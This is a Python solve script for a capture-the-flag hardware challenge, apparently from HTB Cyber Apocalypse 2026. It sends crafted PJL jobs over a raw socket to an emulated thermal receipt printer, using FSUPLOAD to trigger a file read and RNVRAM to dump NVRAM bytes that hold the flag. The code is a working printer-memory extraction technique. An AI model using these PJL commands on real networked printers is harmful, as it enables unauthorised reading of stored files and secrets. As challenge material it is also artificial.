#!/usr/bin/env python3
"""
Thermal Receipt - HTB Cyber Apocalypse 2026: The Salt Crown
Category: Hardware (PJL printer) | Difficulty: Easy

Recovers the NVRAM-stored authorization token from a RiverGate RG-T80II
thermal-receipt printer emulator.

Key idea: the NVRAM slot EJ_AUTH_0421 @ ADDR=53264 (LEN=60) is EMPTY on a cold
read. Reading receipt_0003.txt via @PJL FSUPLOAD in the SAME PJL job lazily
"recalls" the transaction and materialises the slot; only then does RNVRAM
return the flag bytes.

The emulator answers only PRET's ECHO-delimited handshake, so we replicate it
directly over a socket to control exact command ordering.

Usage: python solve.py <IP> <PORT>
"""
import socket, time, re, random, sys

UEL = b"\x1b%-12345X"
EOL = b"\r\n"


def run(host, port, cmds, wait=15.0):
    """Send a PJL job (list of commands) with an ECHO delimiter; read until idle."""
    s = socket.socket()
    s.settimeout(3.0)
    s.connect((host, port))
    token = "DELIMITER" + str(random.randrange(2 ** 16))
    body = EOL.join(c.encode() for c in cmds)
    s.sendall(UEL + body + EOL + b"@PJL ECHO " + token.encode() + EOL + EOL + UEL)
    data = b""
    start = time.time()
    while time.time() - start < wait:
        try:
            chunk = s.recv(65536)
            if not chunk:
                break
            data += chunk
        except socket.timeout:
            break
    s.close()
    return data


def main():
    if len(sys.argv) != 3:
        print("usage: python solve.py <IP> <PORT>")
        sys.exit(1)
    host, port = sys.argv[1], int(sys.argv[2])

    trigger = '@PJL FSUPLOAD NAME="0:/journal/receipt_0003.txt" OFFSET=0 SIZE=241'
    full = {}
    # Split the 60-byte read into two triggered jobs so the emulator does not
    # truncate the response. Each job re-triggers the recall, then reads.
    for lo, hi in [(53264, 53294), (53294, 53324)]:
        cmds = [trigger] + [f"@PJL RNVRAM ADDRESS={a}" for a in range(lo, hi)]
        raw = run(host, port, cmds)
        for a, v in re.findall(rb"ADDRESS\s*=\s*(\d+)\s+DATA\s*=\s*(\d+)", raw):
            if int(v):
                full[int(a)] = int(v)
        time.sleep(0.3)

    val = bytes(full.get(a, 0) for a in range(53264, 53324))
    flag = val.split(b"\x00")[0].decode(errors="replace")
    print("[+] FLAG:", flag)


if __name__ == "__main__":
    main()
